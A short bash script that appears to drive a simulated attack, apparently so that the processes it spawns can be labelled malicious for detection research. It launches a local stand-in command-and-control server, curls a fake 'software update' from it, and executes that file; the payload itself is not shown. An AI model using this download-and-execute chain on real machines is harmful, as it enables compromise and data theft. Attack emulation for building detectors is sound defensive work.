#!/bin/bash
# The attack itself (started by run_attack.sh, which records this process as the attack's root).
# Everything this process starts is part of the attack and gets labelled malicious.
#   stage1.sh PORT WORKDIR ATTACKDIR
PORT="$1"; WORK="$2"; HERE="$3"; C2="127.0.0.1:$PORT"

# attacker infrastructure: C2 server (on a real attack this runs on a remote machine)
cp "$HERE/payload.sh" "$WORK/update.sh"
python3 "$HERE/c2.py" "$PORT" "$WORK" &
C2PID=$!
sleep 2

# initial access: the victim downloads a "software update"
curl -s -o "$WORK/update.sh.dl" "http://$C2/update.sh"
chmod +x "$WORK/update.sh.dl"
sleep 3

# execution: discovery, collection, persistence, exfiltration, beacons, cleanup
"$WORK/update.sh.dl" "$C2"

sleep 2
kill $C2PID 2>/dev/null
wait $C2PID 2>/dev/null
